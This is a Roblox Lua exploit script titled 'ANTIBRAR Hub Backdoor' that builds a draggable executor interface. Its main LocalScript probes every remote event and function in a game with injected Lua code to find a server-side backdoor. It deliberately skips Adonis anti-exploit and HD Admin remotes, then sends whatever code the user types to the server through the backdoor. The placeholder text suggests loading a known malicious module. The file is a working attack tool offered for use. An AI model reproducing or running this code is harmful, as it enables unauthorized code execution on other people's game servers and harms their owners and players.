--[=[
    / \  | \ | |_   _|_ _| __ )|  _ \    / \  |_ _| \ | |  _ \ / _ \_   _|   
   / _ \ |  \| | | |  | ||  _ \| |_) |  / _ \  | ||  \| | |_) | | | || |     
  / ___ \| |\  | | |  | || |_) |  _ <  / ___ \ | || |\  |  _ <| |_| || |     
 /_/ __\_\_|_\_| |_| |___|____/|_| \_\/_/   \_\___|_| \_|_| \_\\___/ |_|____ 
 | |/ /_ _|  _ \                                                      |_____|
 | ' / | || | | |                                                            
 | . \ | || |_| |                                                            
 |_|\_\___|____/    
]=]

-- Instances: 31 | Scripts: 3 | Modules: 0 | Tags: 0
local G2L = {};

-- StarterGui.ANTIBRAR Hub Backdoor
G2L["1"] = Instance.new("ScreenGui", game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui"));
G2L["1"]["Name"] = [[ANTIBRAR Hub Backdoor]];
G2L["1"]["ZIndexBehavior"] = Enum.ZIndexBehavior.Sibling;
G2L["1"]["ResetOnSpawn"] = false;


-- StarterGui.ANTIBRAR Hub Backdoor.Frame
G2L["2"] = Instance.new("Frame", G2L["1"]);
G2L["2"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2"]["Size"] = UDim2.new(0, 482, 0, 276);
G2L["2"]["Position"] = UDim2.new(0.2732, 0, 0.30186, 0);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.UIStroke
G2L["3"] = Instance.new("UIStroke", G2L["2"]);
G2L["3"]["Color"] = Color3.fromRGB(255, 255, 255);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.UIStroke.UIGradient
G2L["4"] = Instance.new("UIGradient", G2L["3"]);
G2L["4"]["Rotation"] = 50;
G2L["4"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 0, 0)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(255, 0, 255))};


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.UICorner
G2L["5"] = Instance.new("UICorner", G2L["2"]);



-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor
G2L["6"] = Instance.new("Folder", G2L["2"]);
G2L["6"]["Name"] = [[Executor]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Execute
G2L["7"] = Instance.new("Frame", G2L["6"]);
G2L["7"]["Visible"] = false;
G2L["7"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7"]["Size"] = UDim2.new(0, 290, 0, 28);
G2L["7"]["Position"] = UDim2.new(0.0217, 0, 0.87081, 0);
G2L["7"]["Name"] = [[Execute]];
G2L["7"]["BackgroundTransparency"] = 1;


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Execute.Button
G2L["8"] = Instance.new("TextButton", G2L["7"]);
G2L["8"]["TextSize"] = 22;
G2L["8"]["TextColor3"] = Color3.fromRGB(52, 216, 0);
G2L["8"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["8"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["8"]["BackgroundTransparency"] = 1;
G2L["8"]["Size"] = UDim2.new(1, 0, 1, 0);
G2L["8"]["Text"] = [[Execute]];
G2L["8"]["Name"] = [[Button]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Execute.UICorner
G2L["9"] = Instance.new("UICorner", G2L["7"]);



-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Execute.UIStroke
G2L["a"] = Instance.new("UIStroke", G2L["7"]);
G2L["a"]["Color"] = Color3.fromRGB(52, 216, 0);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Clear
G2L["b"] = Instance.new("Frame", G2L["6"]);
G2L["b"]["Visible"] = false;
G2L["b"]["BackgroundColor3"] = Color3.fromRGB(0, 0, 0);
G2L["b"]["Size"] = UDim2.new(0, 162, 0, 28);
G2L["b"]["Position"] = UDim2.new(0.64006, 0, 0.87081, 0);
G2L["b"]["Name"] = [[Clear]];
G2L["b"]["BackgroundTransparency"] = 1;


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Clear.Button
G2L["c"] = Instance.new("TextButton", G2L["b"]);
G2L["c"]["TextSize"] = 22;
G2L["c"]["TextColor3"] = Color3.fromRGB(37, 237, 204);
G2L["c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["c"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["c"]["BackgroundTransparency"] = 1;
G2L["c"]["Size"] = UDim2.new(1, 0, 1, 0);
G2L["c"]["Text"] = [[Clear]];
G2L["c"]["Name"] = [[Button]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Clear.UICorner
G2L["d"] = Instance.new("UICorner", G2L["b"]);



-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.Clear.UIStroke
G2L["e"] = Instance.new("UIStroke", G2L["b"]);
G2L["e"]["Color"] = Color3.fromRGB(37, 237, 204);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.ExecutorBox
G2L["f"] = Instance.new("Frame", G2L["6"]);
G2L["f"]["Visible"] = false;
G2L["f"]["BackgroundColor3"] = Color3.fromRGB(23, 23, 23);
G2L["f"]["Size"] = UDim2.new(0, 462, 0, 163);
G2L["f"]["Position"] = UDim2.new(0.01963, 0, 0.2431, 0);
G2L["f"]["Name"] = [[ExecutorBox]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.ExecutorBox.UICorner
G2L["10"] = Instance.new("UICorner", G2L["f"]);



-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.ExecutorBox.TextBox
G2L["11"] = Instance.new("TextBox", G2L["f"]);
G2L["11"]["TextXAlignment"] = Enum.TextXAlignment.Left;
G2L["11"]["TextWrapped"] = true;
G2L["11"]["TextTransparency"] = 0.5;
G2L["11"]["TextSize"] = 14;
G2L["11"]["TextColor3"] = Color3.fromRGB(235, 235, 235);
G2L["11"]["TextYAlignment"] = Enum.TextYAlignment.Top;
G2L["11"]["BackgroundColor3"] = Color3.fromRGB(48, 48, 48);
G2L["11"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["11"]["MultiLine"] = true;
G2L["11"]["ClearTextOnFocus"] = false;
G2L["11"]["PlaceholderText"] = [[require(6666666).load("c00lkidd")]];
G2L["11"]["Size"] = UDim2.new(0, 448, 0, 150);
G2L["11"]["Position"] = UDim2.new(0.01569, 0, 0.04227, 0);
G2L["11"]["Text"] = [[]];
G2L["11"]["BackgroundTransparency"] = 1;


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.ExecutorBox.TextBox.SyntaxHighlights
G2L["12"] = Instance.new("Folder", G2L["11"]);
G2L["12"]["Name"] = [[SyntaxHighlights]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.ExecutorBox.TextBox.Highlight
G2L["13"] = Instance.new("LocalScript", G2L["11"]);
G2L["13"]["Name"] = [[Highlight]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner
G2L["14"] = Instance.new("Frame", G2L["2"]);
G2L["14"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["14"]["Size"] = UDim2.new(0, 370, 0, 107);
G2L["14"]["Position"] = UDim2.new(0.11667, 0, 0.30478, 0);
G2L["14"]["Name"] = [[Scanner]];
G2L["14"]["BackgroundTransparency"] = 1;


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner.UIStroke
G2L["15"] = Instance.new("UIStroke", G2L["14"]);
G2L["15"]["Color"] = Color3.fromRGB(255, 255, 255);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner.UIStroke.UIGradient
G2L["16"] = Instance.new("UIGradient", G2L["15"]);
G2L["16"]["Rotation"] = 50;
G2L["16"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 109)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(255, 232, 172))};


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner.UICorner
G2L["17"] = Instance.new("UICorner", G2L["14"]);



-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner.Button
G2L["18"] = Instance.new("TextButton", G2L["14"]);
G2L["18"]["TextSize"] = 43;
G2L["18"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["18"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["18"]["FontFace"] = Font.new([[rbxasset://fonts/families/GothamSSm.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["18"]["BackgroundTransparency"] = 1;
G2L["18"]["Size"] = UDim2.new(1, 0, 1, 0);
G2L["18"]["Text"] = [[Start Scanning]];
G2L["18"]["Name"] = [[Button]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner.Button.UIGradient
G2L["19"] = Instance.new("UIGradient", G2L["18"]);
G2L["19"]["Rotation"] = 50;
G2L["19"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 109)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(255, 232, 172))};


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Scanner.Button.UIStroke
G2L["1a"] = Instance.new("UIStroke", G2L["18"]);
G2L["1a"]["Color"] = Color3.fromRGB(255, 255, 255);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.TextLabel
G2L["1b"] = Instance.new("TextLabel", G2L["2"]);
G2L["1b"]["TextSize"] = 43;
G2L["1b"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["1b"]["FontFace"] = Font.new([[rbxassetid://12187365977]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["1b"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1b"]["BackgroundTransparency"] = 1;
G2L["1b"]["Size"] = UDim2.new(0, 348, 0, 37);
G2L["1b"]["Text"] = [[ANTIBRAR Hub Backdoor]];
G2L["1b"]["Position"] = UDim2.new(0.13788, 0, 0.05072, 0);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.TextLabel.UIStroke
G2L["1c"] = Instance.new("UIStroke", G2L["1b"]);
G2L["1c"]["Color"] = Color3.fromRGB(255, 255, 255);


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.TextLabel.UIStroke.UIGradient
G2L["1d"] = Instance.new("UIGradient", G2L["1c"]);
G2L["1d"]["Rotation"] = 50;
G2L["1d"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 0, 0)),ColorSequenceKeypoint.new(1.000, Color3.fromRGB(255, 0, 255))};


-- StarterGui.ANTIBRAR Hub Backdoor.LocalScript
G2L["1e"] = Instance.new("LocalScript", G2L["1"]);



-- StarterGui.ANTIBRAR Hub Backdoor.Dragify
G2L["1f"] = Instance.new("LocalScript", G2L["1"]);
G2L["1f"]["Name"] = [[Dragify]];


-- StarterGui.ANTIBRAR Hub Backdoor.Frame.Executor.ExecutorBox.TextBox.Highlight
local function C_13()
local script = G2L["13"];
	local Highlighter = require(script:WaitForChild("Highlighter"))
	
	Highlighter.highlight({
		textObject = script.Parent,
		-- The object to syntax highlight
		-- The source text for highlighting- defaults to textObject.Text
		--	src: string?,
		-- Update even if there are no changes since last highlight
		--	forceUpdate=true,
		-- Lexer for tokenizing src, defaults to the bundled Lua lexer
		--	lexer=true,
	})
	
	local textbox = script.Parent
	textbox.InputChanged:Connect(function()
		if textbox.Text ~= '' then
			textbox.TextTransparency = 1
		else
			textbox.TextTransparency = 0
		end
	end)
end;
task.spawn(C_13);
-- StarterGui.ANTIBRAR Hub Backdoor.LocalScript
local function C_1e()
local script = G2L["1e"];
	GUI=script.Parent.Frame
	
	alphabet={'a','b','c','d','e','f','g','h','i','j','k','l','m','n','o','p','q','r','s','t','u','v','w','x','y','z','A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z'}
	
	backdoor=nil
	HttpService=game:GetService("HttpService")
	
	function debug(text, lvl)
		local func=print
		if lvl==1 then func=print end
		if lvl==2 then func=error end
		if lvl==3 then func=warn end
		func('ANTIBRAR Hub Backdoor: '..text)
	end
	
	function runRemote(remote, data, data2)
	
		if remote:IsA('RemoteEvent') then
			remote:FireServer(data)
		elseif remote:IsA('RemoteFunction') then
			spawn(function() remote:InvokeServer(data) end)
		end
	
	end
	
	function makeVisible(folder, state)
		for i,v in folder:GetDescendants() do
			if v:IsA('Frame') then 
				v.Visible=state
			end
		end
	end
	
	function notify(text)
		game:GetService('StarterGui'):SetCore(
			"SendNotification",
			{
				Title = "ANTIBRAR Hub Backdoor",
				Duration = 6,
				Text = text
			}
		)
	end
	
	
	if _G.LALOL_Hub_Backdoor_Logs_Disabled then
		notify('Logs disabled :(')
	end
	
	makeVisible(GUI, false)
	GUI.Scanner.Visible=true
	GUI.Visible=true
	
	function generateName(lenght)
	
		local text=''
	
		for i=1,lenght do
			text=text..alphabet[math.random(1,#alphabet)]
		end
	
		return text
	
	end
	
	local code
	function findRemote()
	
		local timee=os.clock()
	
		local remotes={}
	
		local protected_backdoor=game:GetService('ReplicatedStorage'):FindFirstChild('lh'..game.PlaceId/6666*1337*game.PlaceId)
		if protected_backdoor and protected_backdoor:IsA('RemoteFunction') then
			while true do
				code=generateName(math.random(12,30))
				if not remotes[code] then break end
			end
			spawn(function() protected_backdoor:InvokeServer("a=Instance.new('Model',workspace)a.Name='"..code.."'") end)
			remotes[code]=protected_backdoor
		end
	
		for i,remote in game:GetDescendants() do
	
			-- Validation Checker
	
			if not remote:IsA('RemoteEvent') then 
				if not remote:IsA('RemoteFunction') then continue end
			end
	
			-- RobloxReplicatedStorage
			if string.split(remote:GetFullName(), '.')[1]=='RobloxReplicatedStorage' then
				debug('Roblox Replicated Storage ('..remote.Name..')', 1)
				continue
			end
	
			if remote.Parent==game:GetService("ReplicatedStorage") or remote.Parent.Parent==game:GetService("ReplicatedStorage") or remote.Parent.Parent.Parent==game:GetService("ReplicatedStorage") then
	
				-- ADONIS Anti-Exploit
				if remote:FindFirstChild('__FUNCTION') or remote.Name=='__FUNCTION' then
					debug('Adonis filter detected ('..remote.Name..')', 1)
					continue
				end
	
				-- HD Admin
				if remote.Parent.Parent.Name=='HDAdminClient' and remote.Parent.Name=='Signals' then
					debug('HD Admin ('..remote.Name..')', 1)
					continue
				end
	
				-- Chat Events
				if remote.Parent.Name=='DefaultChatSystemChatEvents' then
					debug('Chat event ('..remote.Name..')', 1)
					continue
				end
	
			end
	
			-- Backdoor Sender
	
			while true do
				code=generateName(math.random(12,30))
				if not remotes[code] then break end
			end
	
			runRemote(remote, "a=Instance.new('Model',workspace)a.Name='"..code.."'")
			remotes[code]=remote
	
			debug('Sended Backdoor "'..remote:GetFullName()..'"', 1)
	
		end
	
		-- Backdoor Checker
	
		for i=1,100 do
	
			for i,remote in remotes do
				local code=i
	
				if workspace:FindFirstChild(code) then
	
					notify('Backdoor found! '..os.clock()-timee..'s')
	
					backdoor=remote
					debug(remote:GetFullName(), 3)
					GUI.Scanner.Visible=false
					makeVisible(GUI.Executor, true)
	
					return true
				end
				--				debug('"'..remote:GetFullName()..'" seems like not backdoor', 1)
			end
	
			wait()--.1)
	
		end
	
		return false
	
	end
	
	GUI.Executor.Execute.Button.MouseButton1Click:Connect(function()
		local a,b = string.gsub(GUI.Executor.ExecutorBox.TextBox.Text, '%%username%%', game:GetService('Players').LocalPlayer.Name)
	
		local protected_backdoor = game:GetService('ReplicatedStorage'):FindFirstChild('lh'..game.PlaceId/6666*1337*game.PlaceId)
		if protected_backdoor and protected_backdoor:IsA('RemoteFunction') then
			debug('Protected backdoor found', 3)
			spawn(function()
				local boolValue, variantValue = pcall(function() protected_backdoor:InvokeServer(a) end)
				if variantValue ~= nil then
					local splited = string.split(variantValue, ':')
					notify(splited[#splited])
				end
			end)
		else
			runRemote(backdoor, a)
		end
	
		GUI.Executor.Execute.Button.Text = 'Executed!'
		wait(0.5)
		GUI.Executor.Execute.Button.Text = 'Execute'
	end)
	
	GUI.Executor.Clear.Button.MouseButton1Click:Connect(function()
		GUI.Executor.ExecutorBox.TextBox.Text=''
		GUI.Executor.Clear.Button.Text='Cleared!'
		wait(0.5)
		GUI.Executor.Clear.Button.Text='Clear'
	end)
	
	searching=false
	
	GUI.Scanner.Button.MouseButton1Click:Connect(function()
		if not searching then
			searching=true
			debug('Scanning...', 3)
			GUI.Scanner.Button.Text='Scanning...'
			if not findRemote() then
				GUI.Scanner.Button.Text='No backdoor :('
				searching=false
			end
		end
	end)
	
	game:GetService('UserInputService').InputBegan:Connect(function(input, processed)
		if (input.KeyCode == Enum.KeyCode.LeftAlt and not processed) then
			if GUI.Visible then GUI.Visible=false
			else GUI.Visible=true end
		end
	end)
end;
task.spawn(C_1e);
-- StarterGui.ANTIBRAR Hub Backdoor.Dragify
local function C_1f()
local script = G2L["1f"];
	local UIS = game:GetService("UserInputService")
	function dragify(Frame)
		dragToggle = nil
		local dragSpeed = 0.33
		dragInput = nil
		dragStart = nil
		local dragPos = nil
		function updateInput(input)
			local Delta = input.Position - dragStart
			local Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + Delta.X, startPos.Y.Scale, startPos.Y.Offset + Delta.Y)
			game:GetService("TweenService"):Create(Frame, TweenInfo.new(0.15), {Position = Position}):Play()
		end
		Frame.InputBegan:Connect(function(input)
			if (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) and UIS:GetFocusedTextBox() == nil then
				dragToggle = true
				dragStart = input.Position
				startPos = Frame.Position
				input.Changed:Connect(function()
					if input.UserInputState == Enum.UserInputState.End then
						dragToggle = false
					end
				end)
			end
		end)
		Frame.InputChanged:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
				dragInput = input
			end
		end)
		game:GetService("UserInputService").InputChanged:Connect(function(input)
			if input == dragInput and dragToggle then
				updateInput(input)
			end
		end)
	end
	
	dragify(script.Parent.Frame)
end;
task.spawn(C_1f);

return G2L["1"], require;
